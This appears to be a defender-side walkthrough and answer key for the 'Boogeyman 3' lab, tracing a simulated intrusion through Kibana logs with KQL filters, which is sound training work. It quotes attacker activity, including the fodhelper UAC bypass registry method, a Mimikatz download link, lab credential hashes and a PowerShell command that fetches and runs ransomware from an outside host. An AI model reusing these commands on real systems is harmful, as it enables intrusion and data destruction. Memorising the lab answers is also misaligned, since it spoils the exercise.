# Boogeyman 3 👹

The Boogeyman emerges from the darkness again.

## Complete Step-by-Step Guide (Tasks 1 & 2)

This is the final room of the Boogeyman trilogy. Unlike Boogeyman 1 (PCAP + PowerShell JSON logs) and Boogeyman 2 (email + RAM dump in Volatility), Boogeyman 3 takes place entirely inside an Elastic Stack (ELK / Kibana) SIEM containing Windows Event Logs, Sysmon telemetry, and host activity across multiple machines in the Quick Logistics LLC network.

## Task 1: Introduction & Kibana Setup

1. Click Start Lab Machine and wait 3–5 minutes for Elastic Stack to boot.
2. Open the lab URL in your browser and log in with:
* Username: `elastic`
* Password: `elastic`


3. Navigate to Analytics → Discover in the left menu.
4. Critical first step set the time range: Change the Kibana time picker in the top-right corner to Absolute and set it from August 29, 2023 (00:00:00) to August 30, 2023 (23:59:59). If you leave the default "Last 15 minutes", you will see zero logs.
5. Recommended columns to add in Discover (makes reading logs much faster):
* `host.hostname`
* `event.code`
* `process.parent.name` / `process.parent.pid`
* `process.name` / `process.pid`
* `process.command_line`
* `user.name`



## Task 2: The Chaos Inside

### All 15 Questions Explained Step by Step

#### Question 1: What is the PID of the process that executed the initial stage 1 payload?

* **Answer:** 6392
* **KQL Filter in Kibana:**
```text
"ProjectFinancialSummary_Q3.pdf" or html

```


* **Answer:** 6392

<img width="1906" height="910" alt="pid " src="https://github.com/user-attachments/assets/f9a362a2-2c3a-448e-99ee-5445529c21bf" />

---

#### Question 2: The stage 1 payload attempted to implant a file to another location. What is the full command-line value of this execution?

* **Answer:** `"C:\Windows\System32\xcopy.exe" /s /i /e /h D:\review.dat C:\Users\EVAN~1.HUT\AppData\Local\Temp\review.dat`
* **KQL Filter:**
```text
process.parent.pid: 6392

```


* How it works: Filtering for child processes spawned by `mshta.exe` (PID 6392) reveals `xcopy.exe` copying the hidden payload `review.dat` from the mounted ISO drive (`D:\`) into Evan Hutchinson's `AppData\Local\Temp\` folder.
* `/s` copies directories and subdirectories (except empty ones).
* `/i` assumes destination is a directory.
* `/e` copies empty subdirectories too.
* `/h` copies hidden and system files.

<img width="1894" height="920" alt="plus full comman " src="https://github.com/user-attachments/assets/62cf74bc-3a22-4bc7-ace2-1cb306fab17d" />

---

<img width="1902" height="951" alt="answ process full command " src="https://github.com/user-attachments/assets/44ca1f8a-96cf-4e64-a112-06e36358cfec" />

---

#### Question 3: The implanted file was eventually used and executed by the stage 1 payload. What is the full command-line value of this execution?

* **Answer:** `"C:\Windows\System32\rundll32.exe" D:\review.dat,DllRegisterServer`
* **KQL Filter:**
```text
process.parent.pid: 6392

```


* How it works: Even though the attacker copied `review.dat` to Temp, the execution command invoked `rundll32.exe` directly against `D:\review.dat`, calling its exported `DllRegisterServer` function

Click on the plus sign and you will see the full command line:

<img width="1873" height="926" alt="rundll plus click" src="https://github.com/user-attachments/assets/8bdf0948-be23-4c7d-95ae-2bec2e182f6e" />

---

<img width="1893" height="910" alt="answ rundl command " src="https://github.com/user-attachments/assets/d5db1991-3866-4cea-8b01-03f741698799" />

---

#### Question 4: The stage 1 payload established a persistence mechanism. What is the name of the scheduled task created by the malicious script?

* **Answer:** Review
* Filter:
```text
*ScheduledTask*

```


* Than click on the plus sign in the `process.command_line`:
* You will see the name `Register Scheduled Task Review`

<img width="1878" height="916" alt="review plus schtask" src="https://github.com/user-attachments/assets/de80af98-1ba5-4fa3-a4b8-97b10ebc8d30" />

---

<img width="1883" height="928" alt="answr review" src="https://github.com/user-attachments/assets/4bdc6cd9-1b3b-4b03-802e-7bc57b68fc64" />

---

Multiple ways to find the answer:

* **KQL Filter:**
```text
*rundll32* and *ScheduledTask*

```


(Alternative via Sysmon Event ID 11 FileCreate):
```text
event.code: 11 and file.path: *System32\\Tasks*

```


* How it works: A PowerShell script triggered after `rundll32.exe` registered a daily scheduled task named `Review` (stored under `C:\Windows\System32\Tasks\Review`) to re-execute `rundll32.exe` with `review.dat,DllRegisterServer`.



#### Question 5: The execution of the implanted file inside the machine has initiated a potential C2 connection. What is the IP and port used by this connection? (format: IP:port)

* **Answer:** 165.232.170.151:80
* **KQL Filter:**
```text
process.name: "powershell.exe" and event.provider: "Microsoft-Windows-Sysmon" and event.code: 3

```


* How it works: Sysmon Event ID 3 logs Network Connections. Filtering for `powershell.exe` outbound connections reveals the C2 callback to `165.232.170.151` over port 80.

<img width="1889" height="938" alt="ip c2 conn" src="https://github.com/user-attachments/assets/8a7fae8b-468b-4528-9262-0b02a4a68fee" />

---

#### Question 6: The attacker has discovered that the current access is a local administrator. What is the name of the process used by the attacker to execute a UAC bypass?

* **Answer:** fodhelper.exe
* **KQL Filter:**
```text
event.provider: "Microsoft-Windows-Sysmon" and *review.dat*

```


(Sort `@timestamp` ascending and trace the enumeration commands.)
* How it works: `fodhelper.exe` is a trusted, auto-elevating Windows binary used to manage optional features. Attackers abuse its registry lookup (`HKCU\Software\Classes\ms-settings\Shell\Open\command`) to spawn an elevated shell without triggering a UAC prompt.

In this task, the documents utilize the program `fodhelper.exe` (a legitimate Windows tool for managing system features).

<img width="1893" height="948" alt="foodholder exe " src="https://github.com/user-attachments/assets/e99aebc7-3ad0-45ae-a895-935b171898f9" />

---

`fodhelper.exe` belongs to a category of Windows programs that exhibit "auto-elevation" behavior meaning they automatically acquire administrator privileges without triggering a User Account Control (UAC) prompt.
Before launching, the program checks a specific entry in the Windows Registry (`HKCU\Software\Classes\ms-settings\Shell\Open\command`) a location where a standard user (lacking administrative rights) has permission to write data.
An attacker can inject a malicious command (such as `powershell.exe` or `cmd.exe`) into this registry key and then execute `fodhelper.exe`.
When `fodhelper.exe` starts, it runs with administrative privileges, reads the registry key, and executes the command completely silently, without any UAC prompt appearing.
Why this matters for SOC/DFIR analysts:

The attacker does not employ a traditional exploit; instead, they abuse a legitimate Windows tool a technique known as "Living off the Land" (mapped to MITRE ATT&CK T1548.002: Bypass User Account Control).
Successfully bypassing UAC grants "High Integrity" privileges, enabling actions such as installing drivers, disabling security systems, or performing an LSASS dump using tools like Mimikatz.
Since you already know that `review.dat` is the Stage 1 artifact the primary piece of malware from this incident it serves as an excellent correlation thread in Kibana. However, it is not the only way to uncover `fodhelper.exe`:
Using `review.dat`: This allows you to retrieve logs where the file or its associated context appears later in the timeline. By sorting the events by `@timestamp` (in ascending order), you can pinpoint the moment immediately following the "Review" scheduled task and the C2 connection, where the attacker performs privilege escalation.
A cleaner, more realistic SOC approach (without relying on a specific filename):
First, identify the victim user or host (e.g., Evan Hutchinson’s machine, using fields like `user.name` or `host.hostname`).
Next, filter for Sysmon Event ID 1 (process creation) on that host, specifically within the time window immediately following the C2 connection (`165.232.170.151:80`).
Look for unusual binaries running with high integrity, or check for Event ID 13 (RegistryEvent Value Set) involving `ms-settings` this will naturally reveal `fodhelper.exe`.

#### Question 7: Having a high privilege machine access, the attacker attempted to dump the credentials inside the machine. What is the GitHub link used by the attacker to download a tool for credential dumping?

* **Answer:** [https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip](https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip)
* I filter only: `github.com`
* and gave me the answer
* **KQL Filter:**
```text
*github.com* and NOT event.action: "Dns query (rule:DnsQuery)"

```


* How it works: After bypassing UAC, the attacker downloaded Mimikatz directly from the official GitHub releases page.

<img width="1901" height="925" alt="github mimikatz" src="https://github.com/user-attachments/assets/3b8b115e-4a8d-492d-bfc2-092c4aadd508" />

---

#### Question 8: After successfully dumping the credentials inside the machine, the attacker used the credentials to gain access to another machine. What is the username and hash of the new credential pair? (format: username:hash)

* **Answer:** itadmin:F84769D250EB95EB2D7D8B4A1C5613F2
* **KQL Filter:**
```text
*mimikatz.exe*

```


* How it works: Inspecting the process creation / command line logs following Mimikatz execution shows the attacker performing Pass-the-Hash (PtH) using the dumped NTLM hash for the `itadmin` account.

<img width="1894" height="934" alt="itadmin user  pass " src="https://github.com/user-attachments/assets/dfdb1f9c-40cd-41ea-be07-ab6bbc480f93" />

---

#### Question 9: Using the new credentials, the attacker attempted to enumerate accessible file shares. What is the name of the file accessed by the attacker from a remote share?

```text
"WKSTN-0051" and powershell.exe and *file*

```

* **Answer:** IT_Automation.ps1
* How it works: After authenticating as `itadmin`, the attacker enumerated accessible SMB/network shares and read a PowerShell automation script (`IT_Automation.ps1`).

<img width="1893" height="956" alt="it file " src="https://github.com/user-attachments/assets/b6400f17-6feb-4c1c-88b9-ee558fcdaf33" />

---

#### Question 10: After getting the contents of the remote file, the attacker used the new credentials to move laterally. What is the new set of credentials discovered by the attacker? (format: username:password)

From the previous question Q9 on the screenshot you will see after getting the content of the remote file the attacker used the command inside with the new credentials!!!

* **Answer:** QUICKLOGISTICS\allan.smith:Tr!ckyP@ssw0rd987
* How it works: Automation scripts stored on shared drives frequently contain hardcoded service or user credentials. Reading `IT_Automation.ps1` exposed the plaintext domain password for `QUICKLOGISTICS\allan.smith`.

<img width="1893" height="956" alt="new vredential after rem file " src="https://github.com/user-attachments/assets/b9a110a1-1635-4468-989a-7a95e00d8bac" />

---

#### Question 11: What is the hostname of the attacker's lab machine for its lateral movement attempt?

From previous question Q10 when you scroll down after the new credentials command you will see the Computer Name of the user!!!

* **Answer:** WKSTN-1327
* How it works: Looking at the target host in the lateral movement command (or filtering `host.hostname` values in Kibana) reveals the second workstation: `WKSTN-1327`.

<img width="1892" height="936" alt="hostname laterl user" src="https://github.com/user-attachments/assets/c01b131f-5cab-48f9-8e5b-1368ca659aee" />

---

#### Question 12: Using the malicious command executed by the attacker from the first machine to move laterally, what is the parent process name of the malicious command executed on the second compromised machine?

* **Answer:** wsmprovhost.exe
* **KQL Filter:**
```text
host.hostname: "WKSTN-1327" and event.code: 1 and event.provider: "Microsoft-Windows-Sysmon"

```


* How it works: `wsmprovhost.exe` is the Windows Remote Management (WinRM / PowerShell Remoting) host process. Seeing it spawn a malicious command on `WKSTN-1327` is a classic indicator of lateral movement via `Enter-PSSession` or `Invoke-Command`.

<img width="1902" height="954" alt="winrmprvhost exe" src="https://github.com/user-attachments/assets/f8aa6094-62f6-4500-9edc-8539372b9286" />

---

#### Question 13: The attacker then dumped the hashes in this second machine. What is the username and hash of the newly dumped credentials? (format: username:hash)

* **Answer:** administrator:00f80f2538dcb54e7adc715c0e7091ec
* **KQL Filter:**
```text
*mimi* and host.hostname: "WKSTN-1327"

```


* How it works: Mimikatz was run again on `WKSTN-1327`, yielding the local/domain administrator NTLM hash.

<img width="1881" height="939" alt="administrator user hash" src="https://github.com/user-attachments/assets/df3c3024-d826-45bc-b5fb-1392ffee8bbe" />

---

#### Question 14: After gaining access to the domain controller, the attacker attempted to dump the hashes via a DCSync attack. Aside from the administrator account, what account did the attacker dump?

* **Answer:** backupda
* How it works: Using Mimikatz's `lsadump::dcsync` (which impersonates a Domain Controller via the Directory Replication Service Remote Protocol), the attacker extracted password hashes for both `administrator` and `backupda`.
* Filter `mimikatz`
* Click on the `host.name` → `DC01.quicklogistics.org`

<img width="1897" height="951" alt="click plus admin DC Sync" src="https://github.com/user-attachments/assets/0d9b1bd7-d585-47da-aa16-cf20bae66ae1" />

---

Scroll down and you will see the another dump user!!!

<img width="1897" height="951" alt="backuda " src="https://github.com/user-attachments/assets/95774b0a-4ab0-4c2d-8f23-d2a020a4e5f7" />

---

#### Question 15: After dumping the hashes, the attacker attempted to download another remote file to execute ransomware. What is the link used by the attacker to download the ransomware binary?

* Filter:
```text
WKSTN-1327 AND event.provider: "Microsoft-Windows-Sysmon" AND event.code: 1

```


* Scroll and you will find the download execute file the ransomware!!!

<img width="1893" height="942" alt="final answer q15 ransomware boogieman" src="https://github.com/user-attachments/assets/0988e0b3-07d9-43a5-9b2e-794478efe74a" />

---

The screenshot shows the entire final chain of events from DC01, the attacker not only drops the ransomware but also immediately launches it on the target machine. Here is exactly what happens, step by step (chronologically, from top to bottom):

1. Test check (01:54:11 – 01:54:24) On `WKSTN-1327`, `wsmprovhost.exe` (WinRM/PowerShell Remoting) is launched, executing `HOSTNAME.EXE` to confirm that the remote session is active. From `DC01.quicklogistics.org`, the attacker initiates another check (`Invoke-Command -ComputerName WKSTN-0051.quicklogistics.org -ScriptBlock {hostname}`) to verify access to `WKSTN-0051` as well.
2. Downloading and executing the ransomware (01:56:05.018) From `DC01.quicklogistics.org`, the attacker executes the following command: PowerShell `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "Invoke-Command -ComputerName WKSTN-1327.quicklogistics.org -ScriptBlock {iwr [http://ff.sillytechninja.io/ransomboogey.exe](http://ff.sillytechninja.io/ransomboogey.exe) -outfile ransomboogey.exe; .\ransomboogey.exe}"`
What each part does: `Invoke-Command -ComputerName WKSTN-1327.quicklogistics.org`:
Sends the command from the Domain Controller directly to `WKSTN-1327` via WinRM. `iwr [http://ff.sillytechninja.io/ransomboogey.exe](http://ff.sillytechninja.io/ransomboogey.exe) -outfile ransomboogey.exe`: "iwr" is an abbreviation for "Invoke-WebRequest."
It downloads the file "ransomboogey.exe" from the attacker's server (`[http://ff.sillytechninja.io/](http://ff.sillytechninja.io/)`) and saves it locally as "ransomboogey.exe." `; .\ransomboogey.exe`: Immediately after the download (hence the ";" between the commands), it executes the ransomware.
3. Evidence of actual execution (01:56:05.254 – 01:56:06.883) At 01:56:05.254, `wsmprovhost.exe -Embedding` appears again on `WKSTN-1327.quicklogistics.org` (this process receives and executes the remote command). At 01:56:06.883 (just 1.6 seconds later), Sysmon detects the ransomware itself as a new process:
`"C:\Users\administrator\Documents\ransomboogey.exe"`.
A quick note (SOC / DFIR): This represents "Actions on Objectives" / "Impact" (MITRE ATT&CK T1486 Data Encrypted for Impact), achieved via "Lateral Movement" (T1021.006 Windows Remote Management). The most critical evidence of a successful compromise is that we observe not merely a download attempt (`iwr`), but the actual creation of the `ransomboogey.exe` process from `C:\Users\administrator\Documents\`.

### Extra SOC / DFIR Tips:

1. Full Kill Chain Summary (MITRE ATT&CK):
* Initial Access: Spearphishing Attachment (ISO containing `.hta` masquerading as PDF T1566.001).
* Execution: `mshta.exe` → `xcopy.exe` → `rundll32.exe` (T1218.005, T1218.011).
* Persistence: Scheduled Task Review (T1053.005).
* Privilege Escalation: UAC Bypass via `fodhelper.exe` (T1548.002).
* Credential Access: Mimikatz download & LSASS dump (T1003.001), hardcoded creds in `IT_Automation.ps1` (T1552.001), DCSync (T1003.006).
* Lateral Movement: WinRM / PowerShell Remoting (`wsmprovhost.exe` = T1021.006).
* Impact: Attempted ransomware download (T1486).



* Golden Rule in ELK: Always check both time range and hostname (`host.hostname`). When an incident moves laterally from the CEO's workstation to `WKSTN-1327` and then to the DC, filtering by `host.hostname` keeps your timeline clean.
